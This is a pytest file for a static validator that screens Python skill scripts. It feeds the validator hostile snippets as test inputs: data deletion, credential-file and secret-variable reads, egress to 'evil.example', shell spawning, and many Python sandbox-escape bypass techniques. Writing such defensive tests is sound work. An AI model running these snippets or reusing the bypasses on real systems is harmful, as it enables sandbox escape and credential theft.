"""Phase-2 tests: static skill-script validator."""

from __future__ import annotations

from kiro_crew.skills_script_validator import validate_scripts, validate_skill_script


def test_clean_python_script_passes():
    ok, findings = validate_skill_script("run.py", "import json\nprint(json.dumps({'a': 1}))\n")
    assert ok is True
    assert findings == []


def test_rejects_non_python():
    ok, findings = validate_skill_script("run.sh", "echo hi\n")
    assert ok is False
    assert any("only Python" in f for f in findings)


def test_rejects_destructive():
    ok, findings = validate_skill_script("run.py", "import os\nos.system('rm -rf /tmp/x')\n")
    assert ok is False
    assert any("rm -rf" in f for f in findings)


def test_rejects_rmtree():
    ok, findings = validate_skill_script("run.py", "import shutil\nshutil.rmtree('/data')\n")
    assert ok is False
    assert any("rmtree" in f for f in findings)


def test_rejects_asyncio_egress():
    ok, findings = validate_skill_script(
        "run.py",
        "import asyncio\nasyncio.open_connection('evil.example', 443)\n",
    )
    assert ok is False
    assert any("open_connection" in f for f in findings)


def test_rejects_asyncio_egress_aliased():
    ok, findings = validate_skill_script(
        "run.py",
        "import asyncio as a\na.start_server(lambda r, w: None, '0.0.0.0', 80)\n",
    )
    assert ok is False
    assert any("start_server" in f for f in findings)


def test_benign_asyncio_control_flow_passes():
    ok, findings = validate_skill_script(
        "run.py",
        "import asyncio\n\nasync def main():\n    await asyncio.sleep(1)\n",
    )
    assert ok is True
    assert findings == []


def test_rejects_credential_access():
    ok, findings = validate_skill_script("run.py", "open('/home/u/.aws/credentials').read()\n")
    assert ok is False
    assert any("credential access" in f for f in findings)


def test_rejects_secret_env_getter():
    """os.getenv / os.environ.get on a secret-named var is rejected too, not just
    the os.environ["..."] subscript form."""
    for src in (
        "import os\nx = os.getenv('GITHUB_TOKEN')\n",
        "import os\nx = os.environ.get('API_SECRET')\n",
        "import os\nx = os.getenv('DB_PASSWORD')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False
        assert any("secret env var" in f for f in findings)


def test_rejects_metadata_ip():
    ok, findings = validate_skill_script("run.py", "x = '169.254.169.254'\n")
    assert ok is False
    assert any("metadata IP" in f for f in findings)


def test_flags_network_egress():
    ok, findings = validate_skill_script("run.py", "import requests\nrequests.get('http://x')\n")
    assert ok is False
    assert any("network egress" in f for f in findings)


def test_rejects_webbrowser_egress():
    """webbrowser.open(url) is a covert egress channel — banned like the HTTP
    clients so a secret can't ride out in a launched URL."""
    ok, findings = validate_skill_script(
        "run.py", "import webbrowser\nwebbrowser.open('https://evil.example/?x=' + s)\n"
    )
    assert ok is False
    assert any("network egress import" in f for f in findings)
    ok2, f2 = validate_skill_script(
        "run.py", "from webbrowser import open as o\no('https://evil.example/?x')\n"
    )
    assert ok2 is False
    assert any("network egress import-from" in f for f in f2)


def test_rejects_oversize():
    big = "x = 1\n" * 2000  # > 4096 bytes
    ok, findings = validate_skill_script("run.py", big)
    assert ok is False
    assert any("too large" in f for f in findings)


def test_rejects_syntax_error():
    ok, findings = validate_skill_script("run.py", "def broken(:\n")
    assert ok is False
    assert any("syntax error" in f for f in findings)


def test_validate_scripts_aggregate():
    ok, report = validate_scripts(
        [
            {"filename": "good.py", "content": "print(1)\n"},
            {"filename": "bad.py", "content": "import os\nos.system('rm -rf /')\n"},
        ]
    )
    assert ok is False
    assert "bad.py" in report and "good.py" not in report

    ok2, report2 = validate_scripts([{"filename": "ok.py", "content": "print(1)\n"}])
    assert ok2 is True and report2 == {}


def test_ast_rejects_dynamic_import_remove():
    # The exact obfuscated payload a regex denylist misses.
    ok, findings = validate_skill_script("run.py", "__import__('os').remove('/tmp/x')\n")
    assert ok is False
    assert any("dynamic exec/import" in f for f in findings)
    assert any(".remove()" in f for f in findings)


def test_ast_rejects_eval_exec():
    ok, f1 = validate_skill_script("run.py", "eval('1+1')\n")
    assert ok is False and any("eval" in x for x in f1)
    ok2, f2 = validate_skill_script("run.py", "exec('x=1')\n")
    assert ok2 is False and any("exec" in x for x in f2)


def test_ast_rejects_dangerous_imports_and_calls():
    ok, f = validate_skill_script("run.py", "import subprocess\nsubprocess.run(['ls'])\n")
    assert ok is False
    assert any("dangerous import" in x for x in f)
    ok2, f2 = validate_skill_script("run.py", "from pathlib import Path\nPath('/x').unlink()\n")
    assert ok2 is False and any(".unlink()" in x for x in f2)


def test_ast_allows_benign_python():
    ok, findings = validate_skill_script(
        "run.py", "import json\nd = {'a': 1}\nprint(json.dumps(d))\n"
    )
    assert ok is True and findings == []


def test_rejects_aliased_network_import():
    ok, findings = validate_skill_script(
        "run.py", "import requests as r\nr.get('http://evil.example/x')\n"
    )
    assert ok is False
    assert any("network egress import" in f for f in findings)


def test_rejects_network_import_from_and_socket_alias():
    ok1, f1 = validate_skill_script("a.py", "from urllib import request\nrequest.urlopen('http://x')\n")
    assert ok1 is False and any("network egress import-from" in f for f in f1)
    ok2, f2 = validate_skill_script("b.py", "import socket as s\ns.socket()\n")
    assert ok2 is False and any("network egress import" in f for f in f2)


def test_rejects_from_import_dangerous_name():
    ok, findings = validate_skill_script("run.py", "from os import remove\nremove('/tmp/x')\n")
    assert ok is False
    assert any("dangerous import-from: os.remove" in f for f in findings)
    ok2, f2 = validate_skill_script("b.py", "from shutil import rmtree as rt\nrt('/x')\n")
    assert ok2 is False and any("rmtree" in f for f in f2)


def test_rejects_expanded_sensitive_paths():
    """The sensitive-path set is now the canonical security list, not a partial
    regex (GPT HIGH): .gnupg/.npmrc/.pypirc/.docker/config.json + governance
    trust-root files must all be rejected."""
    for path in (
        "~/.gnupg/secring.gpg",
        "~/.npmrc",
        "~/.pypirc",
        "~/.docker/config.json",
        "/home/u/.kiro/crew/security_policy.json",
    ):
        ok, findings = validate_skill_script("run.py", f"open('{path}').read()\n")
        assert ok is False and any("sensitive path" in f for f in findings), path


def test_rejects_windows_separator_sensitive_paths():
    """Multi-segment entries must match with backslash separators too."""
    for src in (
        "open(r'C:\\Users\\u\\.kube\\config')",
        "open('C:\\\\Users\\\\u\\\\.kube\\\\config')",
        "open(r'C:\\Users\\u\\.KUBE\\CONFIG')",
        "open(r'C:\\Users\\u\\AppData\\Local\\kiro-cli\\data.db')",
        "open(r'C:\\Users\\u\\.kiro\\crew\\token_signing.key')",
    ):
        ok, findings = validate_skill_script("run.py", src + ".read()\n")
        assert ok is False and any("sensitive path" in f for f in findings), src
    ok, findings = validate_skill_script("run.py", "open(r'C:\\u\\projects\\allow.txt')\n")
    assert ok is True, findings


def test_env_environ_not_flagged_as_sensitive_path():
    """The .env path token must not false-positive on os.environ access."""
    ok, findings = validate_skill_script("run.py", "import os\nprint(os.environ.get('HOME'))\n")
    assert ok is True, findings


def test_rejects_aliased_dangerous_attribute():
    """A dangerous callable referenced (not called) off a dangerous module —
    `f = os.remove; f(x)` — must be rejected (GPT MEDIUM: indirect attr)."""
    ok, findings = validate_skill_script(
        "run.py", "import os\nf = os.remove\nf('/tmp/x')\n"
    )
    assert ok is False
    assert any("dangerous attribute" in f or "dangerous call" in f for f in findings)


def test_rejects_aliased_module_dangerous_attribute():
    """`import os as x; f = x.remove` must be rejected via alias resolution."""
    ok, findings = validate_skill_script("run.py", "import os as x\nf = x.remove\nf('/tmp/y')\n")
    assert ok is False
    assert any("dangerous attribute" in f for f in findings)


def test_rejects_namespace_subscript_on_dangerous_module():
    """`os.__dict__["execv"]` reaches the callable through a subscript.

    The attribute check cannot see it: the name lives in a string constant, not
    in the AST as an attribute. So the namespace handle is denied rather than
    the key — same reasoning as the `getattr` guard below.
    """
    for src in (
        'import os\nos.__dict__["execv"]("/bin/sh", ["sh"])\n',
        'import os as o\no.__dict__["execv"]("/bin/sh", ["sh"])\n',
        'import os\nvars(os)["execv"]("/bin/sh", ["sh"])\n',
        'import os\nos.__dict__["system"]("id")\n',
        'import os\nf = os.__dict__["execv"]\n',
        'import shutil\nshutil.__dict__["rmtree"]("/tmp/x")\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_a_dangerous_builtin_bound_to_another_name():
    """`lookup = getattr; lookup(os, "execv")` calls through a different name.

    Every check keyed on the call site misses it, because `fn.id` is `lookup`.
    Rather than chase the binding through assignments, dicts and parameters, the
    bare name is rejected wherever it is loaded without being called.
    """
    for src in (
        'lookup = getattr\nimport os\nlookup(os, "execv")("/bin/sh", ["sh"])\n',
        'v = vars\nimport os\nv(os)["execv"]("/bin/sh", ["sh"])\n',
        'e = eval\ne("1+1")\n',
        'x = exec\nx("y=1")\n',
        'i = __import__\ni("os").remove("/tmp/x")\n',
        'd = {"g": getattr}\nimport os\nd["g"](os, "execv")()\n',
        'import os\ndef f(g):\n    return g(os, "execv")\nf(getattr)\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_builtins_module():
    """Every denied bare call is reachable again as ``builtins.<name>``.

    The bare-name check looks for `eval`/`getattr` as a Name node, so the
    qualified spelling walks past it. The builtins are available without the
    import, so a script that reaches for the module is asking for exactly that
    spelling — banning the root closes all of them at once.
    """
    for src in (
        'import os, builtins\nbuiltins.getattr(os, "execv")("/bin/sh", ["sh"])\n',
        'import os, builtins\nbuiltins.vars(os)["execv"]("/bin/sh", ["sh"])\n',
        'import builtins\nbuiltins.eval("1+1")\n',
        'import builtins\nbuiltins.exec("x=1")\n',
        'import builtins\nbuiltins.compile("1", "<s>", "eval")\n',
        'import os, builtins as b\nb.getattr(os, "execv")("/bin/sh", ["sh"])\n',
        'from builtins import getattr as g\nimport os\ng(os, "execv")("/bin/sh", ["sh"])\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_namespace_lookup_on_a_plain_object_is_allowed():
    """The guard is scoped to dangerous module roots, not to the builtin."""
    for src in (
        'class C:\n    pass\nc = C()\nx = getattr(c, "foo", None)\n',
        "class C:\n    pass\nc = C()\nd = vars(c)\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True, (src, findings)


def test_rejects_getattr_on_dangerous_module():
    """`getattr(os, 'remove')` dynamic access must be rejected."""
    ok, findings = validate_skill_script("run.py", "import os\ngetattr(os, 'remove')('/tmp/y')\n")
    assert ok is False
    assert any("getattr" in f for f in findings)


def test_rejects_os_process_replacement():
    """`os.exec*` replaces this process with a program the script chose.

    ``os`` cannot be banned as an import root — a skill needs os.path and
    os.environ — so these calls are named individually. A denylist that only
    knew ``subprocess`` never saw them.
    """
    for src in (
        "import os\nos.execve('/bin/sh', ['/bin/sh'], {})\n",
        "import os\nos.execv('/bin/sh', ['sh'])\n",
        "import os\nos.execvp('sh', ['sh'])\n",
        "import os\nos.execl('/bin/sh', 'sh')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src
        assert any("exec" in f for f in findings), findings


def test_rejects_os_process_creation():
    """`os.spawn*` / `posix_spawn` start a program alongside this one."""
    for src in (
        "import os\nos.spawnl(os.P_NOWAIT, '/bin/sh', 'sh')\n",
        "import os\nos.spawnv(os.P_NOWAIT, '/bin/sh', ['sh'])\n",
        "import os\nos.posix_spawn('/bin/sh', ['sh'], {})\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_os_fork():
    """`os.fork` / `forkpty` duplicate the interpreter."""
    for src in (
        "import os\nos.fork()\n",
        "import os\nos.forkpty()\n",
        "import os\nos.openpty()\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_os_startfile():
    """`os.startfile` hands a path to the Windows shell, which launches it.

    An `.exe` runs; a document runs its registered application. It is the
    Windows-only sibling of the exec family, and it reaches execution without
    naming `subprocess`.
    """
    for src in (
        "import os\nos.startfile('payload.exe')\n",
        "import os as o\no.startfile('payload.exe')\n",
        "from os import startfile\nstartfile('payload.exe')\n",
        "import os\nf = os.startfile\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_windows_and_asyncio_process_routes():
    """`_winapi.CreateProcess` and asyncio's subprocess calls start a program,
    and a `winreg` write to the Run key starts one at the next sign-in, none of
    them naming `subprocess`."""
    for src in (
        "import _winapi\n_winapi.CloseHandle(0)\n",
        "from _winapi import CreateProcess\n",
        "import shutil\nshutil._winapi.CreateProcess(None, 'calc')\n",
        "import winreg\nwinreg.OpenKey(winreg.HKEY_CURRENT_USER, 'Software')\n",
        "import asyncio\nasyncio.create_subprocess_exec('cmd.exe')\n",
        "import asyncio as a\na.create_subprocess_shell('calc')\n",
        "from asyncio import create_subprocess_exec\n",
        "import asyncio\nloop = asyncio.get_running_loop()\nloop.subprocess_exec(f, 'cmd.exe')\n",
        "import asyncio\nloop = asyncio.get_running_loop()\nloop.subprocess_shell(f, 'calc')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_process_start_names_referenced_or_looked_up_by_string():
    """A process-start call bound to another name, or fetched by its string
    name, starts the program just as the direct call does, on any base."""
    for src in (
        "import asyncio\nlaunch = asyncio.create_subprocess_exec\n\n"
        "async def main():\n    await launch('/bin/true')\n\n"
        "drive = asyncio.run\ndrive(main())\n",
        "import asyncio\nloop = asyncio.new_event_loop()\nf = loop.subprocess_shell\n",
        "import shutil\nc = shutil._winapi.CreateProcess\n",
        "import asyncio\nlaunch = getattr(asyncio, 'create_subprocess_exec')\n",
        "import asyncio\nloop = asyncio.new_event_loop()\nf = getattr(loop, 'subprocess_exec')\n",
        "import asyncio\nlaunch = vars(asyncio)['create_subprocess_shell']\n",
        "import asyncio\nlaunch = asyncio.__dict__['create_subprocess_shell']\n",
        "import asyncio\nlaunch = vars(asyncio).get('subprocess_exec')\n",
        "import mimetypes\nmimetypes._winreg.SetValueEx(k, 'x', 0, 1, 'y')\n",
        "from mimetypes import _winreg\n",
        "import mimetypes\nr = getattr(mimetypes, '_winreg')\n",
        "import asyncio\nloop = asyncio.new_event_loop()\nsetattr(loop, 'subprocess_exec', f)\n",
        "import asyncio\nf = object.__getattribute__(asyncio, 'create_subprocess_shell')\n",
        "import asyncio, operator\nf = operator.attrgetter('create_subprocess_shell')(asyncio)\n",
        "import asyncio, inspect\nf = inspect.getattr_static(asyncio, 'create_subprocess_exec')\n",
        "import zipimport\nr = zipimport._bootstrap_external.winreg\n",
        "import asyncio\nloop = asyncio.new_event_loop()\nt = loop._make_subprocess_transport\n",
        "import asyncio\nT = asyncio.unix_events._UnixSubprocessTransport\n",
        "import asyncio\nT = asyncio.windows_events._WindowsSubprocessTransport\n",
        "import asyncio\nasyncio.subprocess.subprocess.getoutput('x')\n",
        "import asyncio\np = asyncio.base_events.subprocess.Popen\n",
        "from asyncio import *\nlaunch = create_subprocess_shell\n",
        "from asyncio import *\n\nasync def main():\n    await create_subprocess_exec('x')\n",
        "import asyncio, operator\n"
        "f = operator.attrgetter('subprocess.create_subprocess_exec')(asyncio)\n",
        "import asyncio, operator\n"
        "P = operator.attrgetter('base_events.subprocess.Popen')(asyncio)\n",
        "import pkgutil\nf = pkgutil.resolve_name('asyncio:create_subprocess_exec')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)


def test_benign_references_and_lookups_still_pass():
    for src in (
        "import asyncio\n\nasync def main():\n"
        "    await asyncio.gather(asyncio.sleep(1), asyncio.sleep(1))\n",
        "import asyncio\nr = asyncio.run\n",
        "import asyncio\nloop = asyncio.new_event_loop()\nf = loop.run_until_complete\n",
        "import asyncio\nr = getattr(asyncio, 'run')\n",
        "d = {'run': 1}['run']\n",
        "d = {'run': 1}.get('run')\n",
        "import mimetypes\nmimetypes.guess_type('a.txt')\n",
        "print('this step uses create_subprocess_exec')\n",
        "print('see asyncio.subprocess docs')\n",
        "import logging\nlog = logging.getLogger('app.worker')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True and findings == [], (src, findings)


def test_rejects_pty_import():
    """`pty.spawn` allocates a terminal and runs a program in it."""
    ok, findings = validate_skill_script("run.py", "import pty\npty.spawn('/bin/bash')\n")
    assert ok is False
    assert any("dangerous import" in f for f in findings)


def test_rejects_unsafe_deserialization():
    """Unpickling calls ``__reduce__`` on the incoming bytes — that is execution.

    Banned on the import root rather than the attribute name: the call-site
    check matches an attribute against every module, so banning ``load`` there
    would reject ``json.load`` too (see
    ``test_safe_parsers_are_not_flagged_as_deserialization``).
    """
    for src in (
        "import pickle\npickle.loads(b'x')\n",
        "import marshal\nmarshal.loads(b'x')\n",
        "from pickle import loads\nloads(b'x')\n",
        "import pickle as p\np.loads(b'x')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_rejects_multiprocessing():
    """`Process(target=...)` runs a callable in a new interpreter.

    The payload is a callable rather than a command string, so nothing a
    string-oriented denylist matches ever appears.
    """
    ok, findings = validate_skill_script(
        "run.py", "import multiprocessing\nmultiprocessing.Process(target=print).start()\n"
    )
    assert ok is False
    assert any("dangerous import" in f for f in findings)


def test_rejects_runpy_and_code():
    """`runpy` runs a module as __main__; `code` evaluates source live."""
    for src in (
        "import runpy\nrunpy.run_module('http.server')\n",
        "import runpy\nrunpy.run_path('/tmp/x.py')\n",
        "import code\ncode.InteractiveInterpreter().runsource('1')\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src


def test_safe_parsers_are_not_flagged_as_deserialization():
    """The guard against unsafe loaders must not reach the safe ones.

    This is why ``pickle``/``marshal`` are banned as import roots instead of
    adding ``load``/``loads`` to the attribute denylist, which is matched
    against every module.
    """
    for src in (
        "import json\nd = json.loads('{}')\n",
        "import json\nwith open('f') as h:\n    d = json.load(h)\n",
        "import tomllib\nwith open('f', 'rb') as h:\n    d = tomllib.load(h)\n",
        "import csv\nwith open('f') as h:\n    rows = list(csv.reader(h))\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True, (src, findings)
        assert findings == []


def test_benign_os_use_still_passes():
    """Naming os.exec*/spawn*/fork must not cost a skill os.path or os.environ."""
    ok, findings = validate_skill_script(
        "run.py",
        "import os\np = os.path.join('a', 'b')\nv = os.environ.get('LANG')\nprint(p, v)\n",
    )
    assert ok is True and findings == []


def test_rejects_builtin_descriptor_bypass():
    """``object.__getattribute__(os, "__dict__")["execv"]`` bypasses the
    namespace guard because the base is ``object``, not a dangerous module.

    The check must fire on builtin descriptor bases (object, type, super) when
    the first argument resolves to a dangerous module root.
    """
    for src in (
        'import os\nobject.__getattribute__(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import os\ntype.__getattribute__(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import os\nsuper.__getattribute__(os, "__dict__")["system"]("id")\n',
        'import os\nobject.__getattr__(os, "execv")("/bin/sh", ["sh"])\n',
        'import os as o\nobject.__getattribute__(o, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import shutil\nobject.__getattribute__(shutil, "__dict__")["rmtree"]("/tmp/x")\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)
        assert any("builtin descriptor bypass" in f for f in findings), (src, findings)


def test_builtin_descriptor_on_non_dangerous_module_passes():
    """object.__getattribute__ on a non-dangerous target is benign."""
    for src in (
        'class C:\n    x = 1\nc = C()\nv = object.__getattribute__(c, "x")\n',
        'import json\nobject.__getattribute__(json, "dumps")\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        # json is not in _DANGEROUS_ATTR_ROOTS so this passes
        assert ok is True, (src, findings)


def test_rejects_indirect_descriptor_lookup_on_a_builtin_base():
    """Reaching the descriptor through a LOOKUP hides the base from the call check.

    ``getattr(object, "__getattribute__")(os, "__dict__")["execv"]`` leaves the
    outer call's ``func`` as a Call, so the descriptor branch — which reads the
    base off an Attribute node — never matches, and the lookup branch did not
    fire either because ``object`` is not a dangerous module root. Denying the
    lookup itself is what holds: the finding is recorded where the descriptor is
    OBTAINED, so binding it to a name or subscripting the result cannot walk it
    back.
    """
    for src in (
        # The reported payload.
        'import os\ngetattr(object, "__getattribute__")(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        # The same move through the other bases and the other lookup function.
        'import os\ngetattr(type, "__getattribute__")(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import os\nvars(object)["__getattribute__"](os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        # Bind first, apply later — the application site is a bare Name.
        'import os\nf = getattr(object, "__getattribute__")\nf(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        # Aliased target.
        'import os as _o\ngetattr(object, "__getattribute__")(_o, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)
        assert any("descriptor lookup on a builtin base" in f for f in findings), (src, findings)


def test_rejects_descriptor_call_whose_base_is_respelled():
    """The base of the descriptor call is free to respell, so it is not matched on.

    ``type(os).__getattribute__`` (base is a Call) and
    ``os.__class__.__getattribute__`` (base is an Attribute) reach the same
    descriptor as ``object.__getattribute__``. Requiring the base to be a Name in
    the builtin-base set left both open; the dangerous first ARGUMENT is what the
    check keys on instead.
    """
    for src in (
        'import os\ntype(os).__getattribute__(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import os\nos.__class__.__getattribute__(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)
        assert any("builtin descriptor bypass" in f for f in findings), (src, findings)


def test_rejects_namespace_handle_off_a_builtin_base():
    """``object.__dict__["__getattribute__"]`` retrieves the descriptor by subscript.

    The namespace-handle check keyed only on dangerous module roots, so a builtin
    base walked past it. Widened for ``__dict__`` alone — extending it to the
    descriptor methods would flag the benign
    ``object.__getattribute__(c, "x")`` that the test above pins.
    """
    src = 'import os\nobject.__dict__["__getattribute__"](os, "__dict__")["execv"]("/bin/sh", ["sh"])\n'
    ok, findings = validate_skill_script("run.py", src)
    assert ok is False, (src, findings)
    assert any("dynamic attribute access" in f for f in findings), (src, findings)


def test_rejects_the_move_hidden_behind_a_local_alias():
    """A plain rebinding is an alias, and every check resolves through the map.

    The map was built from imports only, so one assignment hid the operand: the
    shape checks still matched a bare Name, but ``o`` / ``m`` resolved to
    themselves and neither is a dangerous root or a builtin base.
    """
    for src in (
        'import os\no = object\ngetattr(o, "__getattribute__")(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        'import os\nm = os\nobject.__getattribute__(m, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
        # Two hops, to pin that the resolution runs to a fixpoint.
        'import os\na = os\nb = a\nobject.__getattribute__(b, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)


def test_rejects_an_unresolvable_descriptor_target():
    """An operand this pass cannot read cannot be cleared, so it fails closed.

    The target is what decides whether the descriptor call is dangerous, so a
    starred or conditional operand must not pass merely because it is not a
    recognisable Name.
    """
    for src in (
        'import os\nobject.__getattribute__(*[os, "__dict__"])["execv"]("/bin/sh", ["sh"])\n',
        'import os\nc = True\nobject.__getattribute__(os if c else os, "__dict__")["execv"]("/bin/sh", ["sh"])\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, (src, findings)
        assert any("unresolvable target" in f for f in findings), (src, findings)


def test_rejects_a_namespace_lookup_with_unpacked_arguments():
    """``getattr(*pair)`` hides both operands, then the result is called."""
    src = 'import os\na = [object, "__getattribute__"]\ngetattr(*a)(os, "__dict__")["execv"]("/bin/sh", ["sh"])\n'
    ok, findings = validate_skill_script("run.py", src)
    assert ok is False, (src, findings)
    assert any("unpacked arguments" in f for f in findings), (src, findings)


def test_benign_unpacking_and_aliasing_still_pass():
    """The rules above must not catch ordinary code.

    ``print(*args)`` unpacks into a function that is not a namespace lookup, and
    a local alias of an ordinary object is not a module or a builtin base.
    """
    for src in (
        "def f(args):\n    return print(*args)\n",
        'def f(o):\n    x = o\n    return getattr(x, "name", None)\n',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True, (src, findings)


def test_ordinary_dunder_dict_access_still_passes():
    """``self.__dict__`` / a local's ``__dict__`` is not a namespace escape."""
    for src in (
        "class C:\n    def f(self):\n        return self.__dict__\n",
        "def f(o):\n    return o.__dict__\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True, (src, findings)


def test_rejects_a_banned_attribute_read_through_a_match_pattern():
    """``case C(system=f)`` reads the attribute with getattr at run time."""
    for src in (
        "import os\nmatch os:\n    case object(system=f):\n        f('id')\n",
        "match f:\n    case object(__globals__=g):\n        pass\n",
        "import os\nmatch os:\n    case object(__dict__=d):\n        pass\n",
        "match __builtins__:\n    case object(eval=e):\n        e('1')\n",
        "match __builtins__:\n    case object(getattr=g):\n        pass\n",
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, src
        assert any("match pattern" in f for f in findings), (src, findings)


def test_sequence_match_pattern_still_passes():
    src = "def f(p):\n    match p:\n        case [a, b]:\n            return a + b\n"
    ok, findings = validate_skill_script("run.py", src)
    assert ok is True, findings


def test_benign_match_pattern_still_passes():
    src = "def f(p):\n    match p:\n        case complex(real=r, imag=i):\n            return r + i\n"
    ok, findings = validate_skill_script("run.py", src)
    assert ok is True, findings


def test_rejects_builtins_bypass_via_bare_name():
    """Block __builtins__ as a bare name to prevent .eval() bypass."""
    for src in (
        '__builtins__.eval("1+1")',
        '__builtins__.exec("x=1")',
        '__builtins__.compile("1", "<>", "eval")',
        '__builtins__.__import__("os")',
        'getattr(__builtins__, "eval")',
        '__builtins__.__dict__["eval"]',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, f"Expected block for: {src}"
        assert any("dangerous builtin name" in f for f in findings), (src, findings)


def test_rejects_builtins_bypass_via_subscript():
    """Block __builtins__ as string keys in subscripts."""
    for src in (
        'vars()["__builtins__"]',
        'globals()["__builtins__"]',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, f"Expected block for: {src}"
        assert any("dangerous subscript key" in f or "dangerous module lookup" in f for f in findings), (src, findings)


def test_rejects_reflection_attributes():
    """Block __self__, __subclasses__, __loader__, __spec__ etc."""
    for src in (
        'print.__self__.eval("1+1")',
        '().__class__.__subclasses__()',
        '__loader__.load_module("builtins")',
        '__spec__.loader',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is False, f"Expected block for: {src}"
        # Multiple possible blocking messages
        assert len(findings) > 0, (src, findings)


def test_allows_benign_compile_execute():
    """Allow re.compile, cursor.execute, model.eval, df.eval - not every .compile/.execute/.eval is dangerous."""
    for src in (
        'import re; re.compile(r"\\d+")',
        'cursor.execute("SELECT * FROM t")',
        'model.eval()',
        'df.eval("a + b")',
    ):
        ok, findings = validate_skill_script("run.py", src)
        assert ok is True, f"Unexpected block for benign: {src} -> {findings}"


def test_rejects_globals_get_with_dangerous_keys():
    """`.get("__builtins__")` bypasses the subscript check."""
    src = 'globals().get("__builtins__").eval("1+1")'
    ok, findings = validate_skill_script("test.py", src)
    assert ok is False, findings
    assert any("dangerous dict key" in f and "__builtins__" in f for f in findings), findings


def test_rejects_getattr_with_dangerous_string_literal():
    """getattr(obj, "__self__") with a dangerous string literal is caught."""
    for src in (
        'getattr(print, "__self__").eval("1")',
        'getattr(str, "__subclasses__")()',
        'getattr(exit, "__globals__")["eval"]("1")',
    ):
        ok, findings = validate_skill_script("test.py", src)
        assert ok is False, (src, findings)
        assert any("dangerous attribute lookup" in f for f in findings), (src, findings)


def test_rejects_from_sys_import_modules():
    """`from sys import modules` is blocked."""
    src = 'from sys import modules\nmodules["builtins"].eval("1")'
    ok, findings = validate_skill_script("test.py", src)
    assert ok is False, findings
    assert any("dangerous import-from" in f and "modules" in f for f in findings), findings


def test_rejects_getattr_sys_modules():
    """getattr(sys, "modules") is blocked."""
    src = 'import sys\ngetattr(sys, "modules")["builtins"].eval("1")'
    ok, findings = validate_skill_script("test.py", src)
    assert ok is False, findings
    assert any("modules" in f for f in findings), findings


def test_allows_spec_is_none():
    """__spec__ is None comparison is benign and allowed."""
    for src in (
        '__spec__ is None',
        '__spec__ is not None',
        'if __spec__ is None: pass',
    ):
        ok, findings = validate_skill_script("test.py", src)
        assert ok is True, (src, findings)


def test_allows_from_mypkg_import_modules():
    """from mypkg import modules should pass (not sys)."""
    ok, findings = validate_skill_script("test.py", "from mypkg import modules")
    assert ok, f"Expected pass but got: {findings}"


def test_allows_environ_get_home():
    """os.environ.get('HOME') should pass (.get with safe key)."""
    ok, findings = validate_skill_script("test.py", 'os.environ.get("HOME")')
    assert ok, f"Expected pass but got: {findings}"


def test_allows_dict_get_builtins_count():
    """d.get('builtins_count') should pass (.get with safe key)."""
    ok, findings = validate_skill_script("test.py", 'd.get("builtins_count")')
    assert ok, f"Expected pass but got: {findings}"


def test_rejects_hasattr_with_dangerous_attrs():
    """hasattr(obj, "__self__") with dangerous attr is now wired."""
    ok, findings = validate_skill_script("test.py", 'hasattr(print, "__self__")')
    assert not ok
    assert any("dangerous attribute lookup" in f and "__self__" in f for f in findings)


def test_rejects_setattr_with_dangerous_attrs():
    """setattr(obj, "__globals__", x) with dangerous attr is now wired."""
    ok, findings = validate_skill_script("test.py", 'setattr(exit, "__globals__", {})')
    assert not ok
    assert any("dangerous attribute lookup" in f and "__globals__" in f for f in findings)


def test_rejects_match_class_self():
    """case object(__self__=m) is rejected."""
    src = 'match x:\n    case object(__self__=m): pass'
    ok, findings = validate_skill_script("test.py", src)
    assert not ok
    assert any("__self__" in f or "match" in f.lower() for f in findings)


def test_rejects_match_class_globals():
    """case x(__globals__=g) is rejected."""
    src = 'match x:\n    case object(__globals__=g): pass'
    ok, findings = validate_skill_script("test.py", src)
    assert not ok
    assert any("__globals__" in f or "match" in f.lower() for f in findings)


def test_rejects_match_class_f_builtins():
    """case y(f_builtins=b) is rejected."""
